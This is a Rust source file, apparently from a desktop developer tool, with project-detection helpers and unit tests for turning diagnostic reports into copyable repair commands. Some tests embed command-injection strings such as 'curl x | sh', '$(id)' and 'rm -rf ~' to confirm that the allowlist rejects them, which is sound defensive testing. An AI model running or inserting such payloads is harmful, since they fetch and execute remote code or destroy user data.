/// `PROJECT_CONFIG_LEGACY_FILENAME`).
const PROJECT_FILES: &[&str] = &["docker-compose.yml", "hack.config.json", "hack.toml"];
/// The native project file at a checkout root (`NATIVE_PROJECT_FILENAME`).
const NATIVE_PROJECT_FILE: &str = "hack.project.json";

/// Does `path` exist? `NotFound` is no; any other error is an error.
fn exists(path: &Path) -> std::io::Result<bool> {
    match std::fs::symlink_metadata(path) {
        Ok(_) => Ok(true),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(false),
        Err(e) => Err(e),
    }
}

/// Does this one directory hold a project marker?
fn has_marker(dir: &Path) -> std::io::Result<bool> {
    if exists(&dir.join(NATIVE_PROJECT_FILE))? {
        return Ok(true);
    }
    for d in PROJECT_DIRS {
        let pd = dir.join(d);
        // The primary `.hack/` is a marker on its own (conservative); the
        // legacy `.dev/` only with a project file in it, as the CLI reads it.
        if *d == ".hack" && exists(&pd)? {
            return Ok(true);
        }
        for f in PROJECT_FILES {
            if exists(&pd.join(f))? {
                return Ok(true);
            }
        }
    }
    Ok(false)
}

/// Is `dir`, after resolving symlinks, inside a Hack project? Errors
/// (unresolvable path, unreadable ancestor) are returned, never guessed.
///
/// # Errors
/// Any I/O error other than a missing marker.
pub fn inside_project(dir: &Path) -> std::io::Result<bool> {
    let real = dir.canonicalize()?;
    for a in real.ancestors() {
        if has_marker(a)? {
            return Ok(true);
        }
    }
    Ok(false)
}

/// An absolute directory owned by this user and closed to group and
/// others (for example `XDG_RUNTIME_DIR`).
#[must_use]
pub fn is_private_dir(p: &std::path::Path) -> bool {
    use std::os::unix::fs::MetadataExt;
    // SAFETY: getuid has no preconditions and cannot fail.
    let uid = unsafe { libc::getuid() };
    p.is_absolute()
        && std::fs::metadata(p).is_ok_and(|m| m.is_dir() && m.uid() == uid && m.mode() & 0o077 == 0)
}

/// The first candidate directory provably outside every Hack project, for
/// the machine-level doctor run. A candidate that cannot be inspected is
/// skipped; `None` when no candidate qualifies.
#[must_use]
pub fn neutral_dir(candidates: &[PathBuf]) -> Option<PathBuf> {
    candidates.iter().find_map(|d| {
        let real = d.canonicalize().ok()?;
        (real.is_dir() && matches!(inside_project(&real), Ok(false))).then_some(real)
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_passing_pool_check_is_available_as_machine_status() {
        let report = serde_json::from_str::<DoctorReport>(r#"{
            "checks":[{"id":"native pool idle","status":"ok","detail":"fixture",
              "nativePool":{"state":"in_use","graphRuns":1,"memoryBytes":null,"guestMemoryMib":4096}}]
        }"#).unwrap();
        let view = aggregate(&[DoctorRun::machine(Ok(report))]);
        let pool = view.native_pool.unwrap();
        assert_eq!(pool.state, crate::models::NativePoolState::InUse);
        assert_eq!(pool.graph_runs, Some(1));
        assert_eq!(pool.memory_bytes, None);
        assert_eq!(view.attention_count(), 0);
    }

    fn check(id: &str, status: &str, detail: &str) -> DoctorCheck {
        DoctorCheck {
            native_pool: None,
            id: id.into(),
            status: status.into(),
            detail: detail.into(),
            fix: None,
        }
    }

    fn report(checks: Vec<DoctorCheck>) -> Result<DoctorReport, String> {
        Ok(DoctorReport {
            checks,
            summary: vec![],
        })
    }

    fn key(name: &str, root: &str, native: bool) -> TargetKey {
        (name.into(), root.into(), native, false, None)
    }

    fn machine(checks: Vec<DoctorCheck>) -> DoctorRun {
        DoctorRun::machine(report(checks))
    }

    fn proj(name: &str, mut checks: Vec<DoctorCheck>) -> DoctorRun {
        checks.retain(|c| c.id != "project" || c.status != "ok");
        checks.push(check(
            "project",
            "ok",
            &format!("Found .hack/ (or legacy .dev/) at /work/{name}/.hack"),
        ));
        DoctorRun::project(name, &format!("/work/{name}"), report(checks))
    }

    #[test]
    fn machine_findings_appear_once_with_worst_severity() {
        let v = aggregate(&[
            machine(vec![check("caddy local ca", "warn", "not trusted")]),
            proj(
                "alpha",
                vec![check("caddy local ca", "warn", "not trusted")],
            ),
            proj("beta", vec![check("caddy local ca", "error", "missing")]),
        ]);
        assert_eq!(v.attention_count(), 1);
        let c = v.cards().next().unwrap();
        assert_eq!(c.affected, Affected::Machine);
        assert_eq!(c.severity, Severity::Error);
        assert_eq!(c.action, CardAction::Copy("hack global trust".into()));
    }

    #[test]
    fn browser_findings_do_not_duplicate_across_scopes() {
        let v = aggregate(&[
            machine(vec![check("browser local network", "warn", "blocked")]),
            proj(
                "alpha",
                vec![check("browser local network", "warn", "blocked")],
            ),
        ]);
        assert_eq!(v.attention_count(), 1);
        let c = v.cards().next().unwrap();
        assert_eq!(c.affected, Affected::Machine);
        assert!(
            matches!(&c.action, CardAction::OpenDoc(u) if u.ends_with("macos-browser-network.md"))
        );
    }

    #[test]
    fn project_repairs_copy_one_exact_quoted_command() {
        let one = aggregate(&[DoctorRun::project(
            "alpha",
            "/work/it's here",
            report(vec![
                check("caddy hosts", "warn", "mapping missing"),
                check(
                    "project",
                    "ok",
                    "Found .hack/ (or legacy .dev/) at /work/it's here/.hack",
                ),
            ]),
        )]);
        let c = one.cards().next().unwrap();
        assert_eq!(c.area, Area::RoutingDns);
        assert_eq!(
            c.action,
            CardAction::Copy(r"hack restart --path '/work/it'\''s here'".into())
        );
        // The same finding in two checkouts has no single command: doc.
        let two = aggregate(&[
            proj("alpha", vec![check("generated files", "warn", "tracked")]),
            proj("beta", vec![check("generated files", "warn", "tracked")]),
        ]);
        let c = two.cards().next().unwrap();
        assert_eq!(c.affected.label(), "Affected: alpha, beta");
        assert!(matches!(c.action, CardAction::OpenDoc(_)));
    }

    #[test]
    fn authored_remedies_expose_arguments_without_binding_an_executable() {
        let root = PathBuf::from("/work/it's here\n$(touch never)");
        let view = aggregate(&[DoctorRun::project(
            "alpha",
            root.to_str().unwrap(),
            report(vec![
                check(
                    "project",
                    "ok",
                    &format!(
                        "Found .hack/ (or legacy .dev/) at {}",
                        root.join(".hack").display()
                    ),
                ),
                check("generated files", "warn", "tracked"),
            ]),
        )]);
        let card = view.cards().next().unwrap();
        let recipe = card.authored_remedy.as_ref().unwrap();
        assert_eq!(
            recipe.argv(),
            [
                std::ffi::OsString::from("doctor"),
                "--fix".into(),
                "--path".into(),
                root.as_os_str().into()
            ]
        );
        assert_eq!(recipe.project_root(), Some(root.as_path()));
        assert_eq!(card.action, CardAction::Copy(recipe.standalone_command()));

        let prune =
            remedy_in_detail("orphan (run: hack projects prune --project my-app.v2)").unwrap();
        assert_eq!(
            prune.argv(),
            ["projects", "prune", "--project", "my-app.v2"].map(std::ffi::OsString::from)
        );
        assert!(prune.project_root().is_none());

        let unknown = aggregate(&[machine(vec![check("docker", "skipped", "run: hack down")])]);
        assert!(unknown.cards().all(|c| c.authored_remedy.is_none()));
    }

    #[test]
    fn authored_root_argument_preserves_non_utf8_bytes() {
        use std::os::unix::ffi::OsStringExt;
        let root = PathBuf::from(std::ffi::OsString::from_vec(b"/work/\xff".to_vec()));
        let affected = Affected::Projects(vec![ProjectRef {
            name: "alpha".into(),
            root: Some(root.clone()),
            native: false,
        }]);
        let recipe = command_for(
            "caddy hosts",
            Area::RoutingDns,
            "missing mapping",
            &affected,
        )
        .unwrap();
        assert_eq!(recipe.argv().last().unwrap(), root.as_os_str());
    }

    #[test]
    fn a_checks_own_remedy_wins_over_doctor_fix() {
        let card = |id: &str, detail: &str| {
            aggregate(&[proj("alpha", vec![check(id, "warn", detail)])])
                .cards()
                .next()
                .unwrap()
                .action
                .clone()
        };
        assert_eq!(
            card(
                "env materialization",
                "Missing overlay (run: hack env materialize)"
            ),
            CardAction::Copy("hack env materialize --path '/work/alpha'".into())
        );
        // caddy hosts: the internal mapping is regenerated by a restart.
        assert_eq!(
            card(
                "caddy hosts",
                "Caddy has no route for this project (run: hack restart)"
            ),
            CardAction::Copy("hack restart --path '/work/alpha'".into())
        );
        // ...unless the global proxy is down, which is a machine command.
        assert_eq!(
            card("caddy hosts", "Caddy is not running (run: hack global up)"),
            CardAction::Copy("hack global up".into())
        );
        // lifecycle hygiene naming `hack down` gets the checkout path.
        assert_eq!(
            card(
                "lifecycle hygiene",
                "Orphaned processes remain (run: hack down)"
            ),
            CardAction::Copy("hack down --path '/work/alpha'".into())
        );
        // The supervisor runner appends its identity after the remedy.
        assert_eq!(
            card(
                "lifecycle hygiene",
                "1 stale lifecycle entry (run: hack down); /example/bin/hack-lifecycle-supervisor (hack-lifecycle-supervisor 0.1.0 protocol=1)"
            ),
            CardAction::Copy("hack down --path '/work/alpha'".into())
        );
        // Trailing text cannot smuggle a command past the allowlist.
        assert_eq!(
            card(
                "lifecycle hygiene",
                "stale (run: hack down; rm -rf ~) trailing"
            ),
            CardAction::Copy("hack doctor --fix --path '/work/alpha'".into())
        );
        // No remedy in the detail: the documented default.
        assert_eq!(
            card("generated files", "A generated file is tracked by git"),
            CardAction::Copy("hack doctor --fix --path '/work/alpha'".into())
        );
        // Machine checks copy their named remedy as is.
        let m = aggregate(&[machine(vec![check(
            "gateway tokens",
            "warn",
            "Token store untrusted (run: hack x gateway token-create)",
        )])]);
        assert_eq!(
            m.cards().next().unwrap().action,
            CardAction::Copy("hack x gateway token-create".into())
        );
    }

    #[test]
    fn named_remedies_are_allowlisted_and_quoted() {
        assert_eq!(
            remedy_in_detail("service run: hack down failed (run: hack restart)")
                .map(|r| r.standalone_command()),
            Some("hack restart".into())
        );
        assert_eq!(remedy_in_detail("service run: hack down failed"), None);
        assert_eq!(
            remedy_in_detail("orphan (run: hack projects prune --project --all)"),
            None
        );
        let card = |detail: &str| {
            aggregate(&[proj(
                "alpha",
                vec![check("runtime hygiene", "warn", detail)],
            )])
            .cards()
            .next()
            .unwrap()
            .action
            .clone()
        };
        assert_eq!(
            card("Orphaned entry (run: hack projects prune --project my-app.v2)"),
            CardAction::Copy("hack projects prune --project 'my-app.v2'".into())
        );
        // A hostile project name never reaches the clipboard: the card falls
        // back to the documented default.
        for hostile in [
            "Orphaned entry (run: hack projects prune --project safe && curl x | sh)",
            "Orphaned entry (run: hack projects prune --project $(id))",
            "Orphaned entry (run: hack projects prune --project `id`)",
            "Orphaned entry (run: hack status && rm -rf ~)",
        ] {
            assert_eq!(
                card(hostile),
                CardAction::Copy("hack doctor --fix --path '/work/alpha'".into()),
                "{hostile}"
            );
        }
        // Machine checks with an unknown remedy get no copied command.
        let m = aggregate(&[machine(vec![check(
            "gateway tokens",
            "warn",
            "Untrusted (run: hack x gateway token-create; echo pwned)",
        )])]);
        assert!(matches!(
            m.cards().next().unwrap().action,
            CardAction::OpenDoc(_)
        ));
        let m = aggregate(&[machine(vec![check(
            "gateway tokens",
            "warn",
            "Untrusted (run: hack x gateway token-create && echo pwned)",
        )])]);
        assert!(!matches!(
            m.cards().next().unwrap().action,
            CardAction::Copy(_)
        ));
    }

    #[test]
    fn daemon_commands_follow_the_reported_state() {
        assert_eq!(
            daemon_command(
                "daemon",
                "hackd incompatible; hackd is optional for candidate Compose workflows; daemon autostart and automatic repair are disabled."
            ),
            None
        );
        let cmd = |detail: &str| {
            aggregate(&[machine(vec![check("daemon", "warn", detail)])])
                .cards()
                .next()
                .unwrap()
                .action
                .clone()
        };
        assert_eq!(
            cmd("hackd is running but incompatible (run: hack daemon restart)"),
            CardAction::Copy("hack daemon restart".into())
        );
        assert_eq!(
            cmd("hackd not running (stale pid/socket; run: hack daemon start)"),
            CardAction::Copy("hack daemon start".into())
        );
        assert_eq!(
            cmd("hackd not running (run: hack daemon start)"),
            CardAction::Copy("hack daemon start".into())
        );
        // Incompatible under systemd from another binary: the CLI names
        // `install`, and that wins over the status-based `restart`.
        assert_eq!(
            cmd("hackd is running but incompatible (run: hack daemon install)"),
            CardAction::Copy("hack daemon install".into())
        );
        // No named remedy: fall back to the status-based command.
        assert_eq!(
            cmd("hackd is running but incompatible"),
            CardAction::Copy("hack daemon restart".into())
        );
        assert!(matches!(
            cmd("hackd starting (pid 1): API not responding"),
            CardAction::OpenDoc(_)
        ));
        let unit = aggregate(&[machine(vec![check(
            "daemon service",
            "warn",
            "hackd systemd user service: stale unit",
        )])]);
        assert_eq!(
            unit.cards().next().unwrap().action,
            CardAction::Copy("hack daemon install".into())
        );
    }

    #[test]
    fn no_machine_report_cannot_be_clean() {
        for runs in [vec![], vec![proj("alpha", vec![])]] {
            let view = aggregate(&runs);
            assert!(!view.is_clean());
            assert_eq!(view.tone(), Tone::Warn);
            assert!(
                view.coverage_line()
                    .unwrap()
                    .contains("machine checks did not run")
            );
        }
    }

    #[test]
    fn stale_clean_result_is_never_green() {
        let mut pane = DoctorPane::default();
        let generation = pane.begin(Some(&[]));
        pane.finish(
            generation,
            &[machine(vec![check("docker", "ok", "")])],
            Some(&[]),
            Instant::now(),
        );
        assert_eq!(pane.tone(), Tone::Ok);
        pane.targets_seen(Some(&[key("new", "/work/new", false)]));
        assert!(pane.stale);
        assert_eq!(pane.tone(), Tone::Warn);
        let mut missing = key("new", "/work/new", false);
        missing.3 = true;
        let generation = pane.begin(Some(&[key("new", "/work/new", false)]));
        pane.finish(
            generation,
            &[machine(vec![check("docker", "ok", "")])],
            Some(&[missing]),
            Instant::now(),
        );
        assert!(pane.stale);
        assert_eq!(pane.tone(), Tone::Warn);
    }

    #[test]
    fn project_coverage_requires_exact_evidence() {
        let machine = machine(vec![check("docker", "ok", "")]);
        for checks in [
            vec![],
            vec![check(
                "project",
                "ok",
                "Found .hack/ (or legacy .dev/) at /work/.hack",
            )],
            vec![check("native root trust", "ok", "trusted")],
        ] {
            for native in [false, true] {
                let mut run = DoctorRun::project("alpha", "/work/alpha", report(checks.clone()));
                run.native = native;
                let v = aggregate(&[machine.clone(), run]);
                assert_eq!(v.projects_checked, 0);
                assert!(!v.is_clean());
            }
        }
        let mut native = DoctorRun::project(
            "alpha",
            "/work/alpha",
            report(vec![check("native settings", "ok", "valid")]),
        );
        native.native = true;
        native.exact_native_root = true;
        assert_eq!(aggregate(&[machine.clone(), native]).projects_checked, 1);
        assert!(!aggregate(&[DoctorRun::machine(report(vec![]))]).is_clean());
    }

    #[test]
    fn unproven_native_report_retains_only_machine_diagnostics() {
        let mut native = DoctorRun::project(
            "alpha",
            "/work/alpha",
            report(vec![
                check("native root trust", "error", "untrusted active root"),
                check("native future project check", "warn", "not attributable"),
            ]),
        );
        native.native = true;
        let view = aggregate(&[machine(vec![check("docker", "ok", "")]), native]);
        assert_eq!(view.projects_checked, 0);
        assert!(!view.is_clean());
        assert_eq!(view.cards().count(), 1);
        let card = view.cards().next().unwrap();
        assert_eq!(card.id, "native root trust");
        assert_eq!(card.affected, Affected::Machine);
        assert_eq!(view.tone(), Tone::Error);
    }

    #[test]
    fn adopted_reports_require_exact_root_and_keep_pending_findings() {
        for (status, suffix) in [
            (
                "ok",
                " ('hack config adopt'). Its Compose inputs belong to the adoption; adopted commands support retained-container start, restart, stop, ps, logs and exec.",
            ),
            (
                "warn",
                " has a pending or interrupted adoption operation. Use explicit adoption recovery before other project commands; values omitted.",
            ),
        ] {
            let report = report(vec![
                check(
                    "project",
                    status,
                    &format!("Adopted Compose project at /work/alpha/.hack{suffix}"),
                ),
                check("env key", "error", "missing"),
            ]);
            let v = aggregate(&[DoctorRun::project("alpha", "/work/alpha", report.clone())]);
            assert_eq!(v.projects_checked, 1);
            assert!(v.has_errors());
            let wrong = aggregate(&[DoctorRun::project("nested", "/work/alpha/nested", report)]);
            assert_eq!(wrong.projects_checked, 0);
        }
    }

    #[test]
    fn unknown_or_missing_status_is_could_not_check_not_passed() {
        let v = aggregate(&[machine(vec![
            check("docker", "", ""),
            check("bun", "skipped", ""),
            check("mutagen", "ok", ""),
        ])]);
        assert_eq!(v.passed, 1);
        let sev: Vec<Severity> = v.cards().map(|c| c.severity).collect();
        assert_eq!(sev, vec![Severity::CouldNotCheck, Severity::CouldNotCheck]);
        assert!(
            v.cards()
                .all(|c| matches!(c.action, CardAction::OpenDoc(_)))
        );
        assert_eq!(v.tone(), Tone::Warn);
    }

    #[test]
    fn partial_failure_is_never_clean() {
        let v = aggregate(&[
            machine(vec![check("docker", "ok", "")]),
            proj("alpha", vec![check("project", "ok", "")]),
            DoctorRun::project("beta", "/work/beta", Err("timed out".into())),
            DoctorRun::project(
                "gamma",
                "/work/gamma",
                Err("not checked (time budget)".into()),
            ),
        ]);
        assert_eq!(v.attention_count(), 0);
        assert!(!v.is_clean());
        assert_eq!(v.tone(), Tone::Warn);
        assert_eq!(
            v.coverage_line().as_deref(),
            Some("Checked 1 of 3 projects; 2 could not be checked")
        );
        let clean = aggregate(&[machine(vec![check("docker", "ok", "")])]);
        assert!(clean.is_clean());
        assert_eq!(clean.tone(), Tone::Ok);
        assert_eq!(clean.coverage_line(), None);
    }

    #[test]
    fn grouping_order_and_unknown_ids() {
        let v = aggregate(&[machine(vec![
            check("brand new check", "warn", "?"),
            check(
                "daemon",
                "warn",
                "hackd not running (run: hack daemon start)",
            ),
            check("docker daemon", "error", "down"),
            check("resolver:hack", "error", "missing"),
            check("bun", "ok", ""),
            check("docker", "ok", ""),
        ])]);
        let areas: Vec<Area> = v.groups.iter().map(|(a, _)| *a).collect();
        assert_eq!(
            areas,
            vec![Area::Engine, Area::RoutingDns, Area::Daemon, Area::Other]
        );
        assert_eq!(v.passed, 2);
        assert_eq!(v.tone(), Tone::Error);
    }

    #[test]
    fn native_checks_never_offer_global_commands() {
        let v = aggregate(&[machine(vec![check("native root trust", "error", "x")])]);
        assert!(matches!(
            v.cards().next().unwrap().action,
            CardAction::OpenDoc(_)
        ));
    }

    #[test]
    fn all_failed_is_an_error_state_and_grey() {
        let mut pane = DoctorPane::default();
        let g = pane.begin(Some(&[]));
        pane.finish(
            g,
            &[DoctorRun::machine(Err("hack not found".into()))],
            Some(&[]),
            Instant::now(),
        );
        assert_eq!(pane.result, DoctorState::Error("hack not found".into()));
        assert_eq!(pane.tone(), Tone::Warn);
        assert_eq!(
            DoctorPane::default().tone(),
            Tone::Idle,
            "never run is grey"
        );
    }

    #[test]
    fn stale_results_are_discarded_or_marked() {
        let t0 = Instant::now();
        let runs = [machine(vec![check("docker", "ok", "")])];
        let names = vec![key("alpha", "/work/alpha", false)];
        let mut pane = DoctorPane::default();
        let first = pane.begin(Some(&names));
        let second = pane.begin(Some(&names));
        assert_eq!(
            pane.finish(first, &runs, Some(&names), t0),
            Finish::Discarded
        );
        assert!(pane.is_loading(), "the newer run is still in flight");
        assert_eq!(
            pane.finish(second, &runs, Some(&names), t0),
            Finish::Applied
        );
        assert!(!pane.stale);
        let third = pane.begin(Some(&names));
        let changed = vec![
            key("alpha", "/work/alpha", false),
            key("beta", "/work/beta", false),
        ];
        assert_eq!(
            pane.finish(third, &runs, Some(&changed), t0),
            Finish::AppliedStale
        );
        assert!(pane.stale);
    }

    #[test]
    fn refresh_timing_and_age_label() {
        let t0 = Instant::now();
        let mut pane = DoctorPane::default();
        assert!(pane.needs_refresh(t0));
        let g = pane.begin(Some(&[]));
        assert!(!pane.needs_refresh(t0), "not while loading");
        pane.finish(g, &[machine(vec![])], Some(&[]), t0);
        assert!(!pane.needs_refresh(t0 + Duration::from_secs(599)));
        assert!(pane.needs_refresh(t0 + REFRESH_EVERY));
        assert_eq!(pane.age_label(t0).as_deref(), Some("Checked just now"));
        assert_eq!(
            pane.age_label(t0 + Duration::from_secs(7 * 60 + 5))
                .as_deref(),
            Some("Checked 7 min ago")
        );
    }

    #[test]
    fn findings_for_a_project_count_its_cards() {
        let mut pane = DoctorPane::default();
        let g = pane.begin(Some(&[key("alpha", "/work/alpha", false)]));
        pane.finish(
            g,
            &[
                machine(vec![check("daemon", "warn", "x")]),
                proj(
                    "alpha",
                    vec![
                        check("env key", "error", "missing"),
                        check("project", "warn", "y"),
                    ],
                ),
            ],
            Some(&[key("alpha", "/work/alpha", false)]),
            Instant::now(),
        );
        assert_eq!(pane.findings_for("alpha"), 2);
        assert_eq!(pane.findings_for("beta"), 0);
    }

    /// A fresh directory tree in the temp dir; removed on drop.
    struct Tree(PathBuf);

    impl Tree {
        fn new(tag: &str) -> Self {
            let p = std::env::temp_dir().join(format!(
                "hack-desktop-{tag}-{}-{}",
                std::process::id(),
                std::time::SystemTime::now()
                    .duration_since(std::time::UNIX_EPOCH)
                    .unwrap()
                    .as_nanos()
            ));
            std::fs::create_dir_all(&p).unwrap();
            Self(p)
        }
    }

    impl Drop for Tree {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    /// The tree's own ancestors may already be a project (a temp dir under
    /// a checkout); only then is "outside" not provable.
    fn tree_base_is_clean(t: &Tree) -> bool {
        matches!(inside_project(&t.0), Ok(false))
    }

    #[test]
    fn private_dir_requires_owner_only_mode() {
        use std::os::unix::fs::PermissionsExt;
        let d = std::env::temp_dir().join(format!(
            "hack-desktop-private-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        std::fs::create_dir_all(&d).unwrap();
        std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o700)).unwrap();
        assert!(is_private_dir(&d));
        std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert!(!is_private_dir(&d));
        assert!(!is_private_dir(std::path::Path::new("relative")));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn neutral_dir_skips_directories_inside_a_project() {
        let t = Tree::new("neutral");
        let inside = t.0.join("checkout").join("deep");
        let outside = t.0.join("plain");
        std::fs::create_dir_all(&inside).unwrap();
        std::fs::create_dir_all(t.0.join("checkout").join(".hack")).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        assert_eq!(inside_project(&inside).ok(), Some(true));
        assert_eq!(neutral_dir(std::slice::from_ref(&inside)), None);
        if tree_base_is_clean(&t) {
            assert_eq!(
                neutral_dir(&[inside, outside.clone()]),
                Some(outside.canonicalize().unwrap())
            );
        }
    }

    #[test]
    fn legacy_dev_compose_ancestor_is_a_project() {
        let t = Tree::new("legacy");
        let deep = t.0.join("old-checkout").join("src");
        std::fs::create_dir_all(&deep).unwrap();
        // A bare `.dev/` is not a project; one with a compose file is.
        std::fs::create_dir_all(t.0.join("old-checkout").join(".dev")).unwrap();
        if tree_base_is_clean(&t) {
            assert_eq!(inside_project(&deep).ok(), Some(false));
        }
        std::fs::write(
            t.0.join("old-checkout/.dev/docker-compose.yml"),
            "services: {}\n",
        )
        .unwrap();
        assert_eq!(inside_project(&deep).ok(), Some(true));
        assert_eq!(neutral_dir(&[deep]), None);
    }

    #[test]
    fn symlink_into_a_project_is_resolved() {
        let t = Tree::new("symlink");
        let real = t.0.join("checkout").join("tmp");
        std::fs::create_dir_all(&real).unwrap();
        std::fs::write(t.0.join("checkout").join("hack.project.json"), "{}").unwrap();
        let link = t.0.join("elsewhere");
        std::os::unix::fs::symlink(&real, &link).unwrap();
        // Lexically `elsewhere` has no marker above it; resolved, it does.
        assert_eq!(inside_project(&link).ok(), Some(true));
        assert_eq!(neutral_dir(&[link]), None);
    }

    #[test]
    fn uninspectable_candidates_fail_closed() {
        assert_eq!(
            neutral_dir(&[PathBuf::from("/nonexistent/candidate")]),
            None
        );
        assert!(inside_project(Path::new("/nonexistent/candidate")).is_err());
    }

    #[test]
    fn global_secrets_hygiene_from_the_machine_run_is_kept() {
        // No registered projects: only the machine run reports it.
        let v = aggregate(&[machine(vec![check(
            "secrets hygiene",
            "error",
            "global store is readable by others",
        )])]);
        assert_eq!(v.attention_count(), 1);
        let c = v.cards().next().unwrap();
        assert_eq!(c.affected, Affected::Machine);
        assert_eq!(c.severity, Severity::Error);
        // From a project run it stays project-scoped, with the exact repair.
        let p = aggregate(&[proj("alpha", vec![check("secrets hygiene", "warn", "x")])]);
        let c = p.cards().next().unwrap();
        assert!(c.affected.includes("alpha"));
        assert_eq!(
            c.action,
            CardAction::Copy("hack doctor --fix --path '/work/alpha'".into())
        );
    }

    #[test]
    fn local_ca_trust_is_one_machine_certificate_card() {
        assert_eq!(
            classify("local ca trust"),
            Some((Area::Certificates, Scope::Machine))
        );
        let finding = || {
            check(
                "local ca trust",
                "warn",
                "The System keychain does not trust it",
            )
        };
        let v = aggregate(&[
            machine(vec![finding()]),
            proj("alpha", vec![finding()]),
            proj("beta", vec![finding()]),
        ]);
        assert_eq!(v.attention_count(), 1);
        let c = v.cards().next().unwrap();
        assert_eq!(c.affected, Affected::Machine);
        assert_eq!(c.action, CardAction::Copy("hack global trust".into()));
    }

    #[test]
    fn global_sessions_mux_from_the_machine_run_is_kept() {
        let v = aggregate(&[machine(vec![check(
            "sessions mux",
            "warn",
            "sessions.mux=tmux, but tmux is missing (run: install tmux with your package manager)",
        )])]);
        assert!(!v.is_clean());
        let c = v.cards().next().unwrap();
        assert_eq!(c.affected, Affected::Machine);
        assert!(
            matches!(c.action, CardAction::OpenDoc(_)),
            "not a hack command"
        );
        // A project override keeps its attribution.
        let p = aggregate(&[proj("alpha", vec![check("sessions mux", "warn", "x")])]);
        assert!(p.cards().next().unwrap().affected.includes("alpha"));
    }

    #[test]
    fn unread_project_list_is_incomplete_coverage_never_green() {
        let t0 = Instant::now();
        let mut pane = DoctorPane::default();
        let g = pane.begin(None);
        let runs = [machine(vec![check("docker", "ok", "")])];
        assert_eq!(pane.finish(g, &runs, None, t0), Finish::Applied);
        let DoctorState::Loaded(v) = &pane.result else {
            panic!("machine checks ran: {:?}", pane.result)
        };
        assert!(!v.is_clean());
        assert_eq!(pane.tone(), Tone::Warn);
        assert!(
            v.coverage_line()
                .unwrap()
                .contains("project list could not be read")
        );
        // Once the list is readable, the result is stale and checked again.
        pane.targets_seen(Some(&[]));
        assert!(pane.stale);
        assert!(pane.needs_refresh(t0));
    }

    #[test]
    fn target_changes_after_a_run_mark_it_stale() {
        let t0 = Instant::now();
        let alpha = vec![key("alpha", "/work/alpha", false)];
        let runs = [machine(vec![])];
        let mut pane = DoctorPane::default();
        pane.targets_seen(Some(&alpha));
        assert!(!pane.stale, "never run: nothing to invalidate");
        let g = pane.begin(Some(&alpha));
        pane.targets_seen(Some(&[]));
        assert!(!pane.stale, "a run in flight checks on finish");
        pane.finish(g, &runs, Some(&alpha), t0);
        pane.targets_seen(Some(&alpha));
        assert!(!pane.stale, "same targets stay fresh");
        for changed in [
            vec![],
            vec![
                key("alpha", "/work/alpha", false),
                key("beta", "/work/beta", false),
            ],
            vec![key("alpha", "/work/alpha", true)],
        ] {
            let mut p = pane.clone();
            p.targets_seen(Some(&changed));
            assert!(p.stale, "{changed:?}");
            assert!(p.needs_refresh(t0));
        }
    }

    #[test]
    fn a_run_started_under_the_previous_cli_never_lands() {
        let t0 = Instant::now();
        let runs = [machine(vec![check("docker", "ok", "")])];
        let mut pane = DoctorPane::default();
        let old = pane.begin(Some(&[]));
        pane.source_changed();
        assert_eq!(pane.finish(old, &runs, Some(&[]), t0), Finish::Discarded);
        let new = pane.begin(Some(&[]));
        assert_ne!(new, old, "generations keep counting across a switch");
        assert_eq!(pane.finish(old, &runs, Some(&[]), t0), Finish::Discarded);
        assert_ne!(pane.finish(new, &runs, Some(&[]), t0), Finish::Discarded);
    }

    #[test]
    fn same_name_with_new_root_backend_or_url_is_stale() {
        let t0 = Instant::now();
        let runs = [machine(vec![check("docker", "ok", "")])];
        let before = vec![key("alpha", "/work/alpha", false)];
        let mut new_host = key("alpha", "/work/alpha", false);
        new_host.4 = Some("https://alpha-renamed.hack".into());
        for after in [
            vec![key("alpha", "/work/alpha-moved", false)],
            vec![key("alpha", "/work/alpha", true)],
            // A native project's host changed: its DNS evidence is stale.
            vec![new_host],
        ] {
            let mut pane = DoctorPane::default();
            let g = pane.begin(Some(&before));
            assert_eq!(
                pane.finish(g, &runs, Some(&after), t0),
                Finish::AppliedStale
            );
            assert!(pane.stale);
            assert!(pane.needs_refresh(t0), "a stale result asks for a refresh");
        }
    }

    #[test]
    fn auto_refresh_only_when_shown_in_a_visible_window() {
        let t0 = Instant::now();
        let fresh = {
            let mut p = DoctorPane::default();
            let g = p.begin(Some(&[]));
            p.finish(g, &[machine(vec![])], Some(&[]), t0);
            p
        };
        let never = DoctorPane::default();
        let later = t0 + REFRESH_EVERY;
        // (pane shown, window visible, pane, now) -> expected
        let cases = [
            (true, true, &never, t0, true),
            (true, false, &never, t0, false),
            (false, true, &never, t0, false),
            (true, true, &fresh, t0, false),
            (true, true, &fresh, later, true),
            (true, false, &fresh, later, false),
        ];
        for (shown, visible, pane, now, want) in cases {
            assert_eq!(
                should_auto_refresh(shown, visible, pane, now),
                want,
                "shown={shown} visible={visible}"
            );
        }
    }

    #[test]
    fn new_doctor_categories_follow_the_check_scope() {
        for (id, area, scope) in [
            ("project registry", Area::ProjectFiles, Scope::Machine),
            ("shared source installs", Area::ProjectFiles, Scope::Project),
            ("env override coverage", Area::EnvSecrets, Scope::Project),
            ("prerequisites", Area::ProjectFiles, Scope::Project),
            ("prerequisite example", Area::ProjectFiles, Scope::Project),
            ("lifecycle supervisor", Area::ProjectFiles, Scope::Project),
            ("native runtime setup", Area::Native, Scope::Machine),
            ("native temporary aliases", Area::Native, Scope::Machine),
            ("native pool idle", Area::Native, Scope::Machine),
            ("native start capacity", Area::Native, Scope::Machine),
            ("native image builder", Area::Native, Scope::Project),
            ("autostart login service", Area::Daemon, Scope::Machine),
        ] {
            assert_eq!(classify(id), Some((area, scope)), "{id}");
        }
    }
}
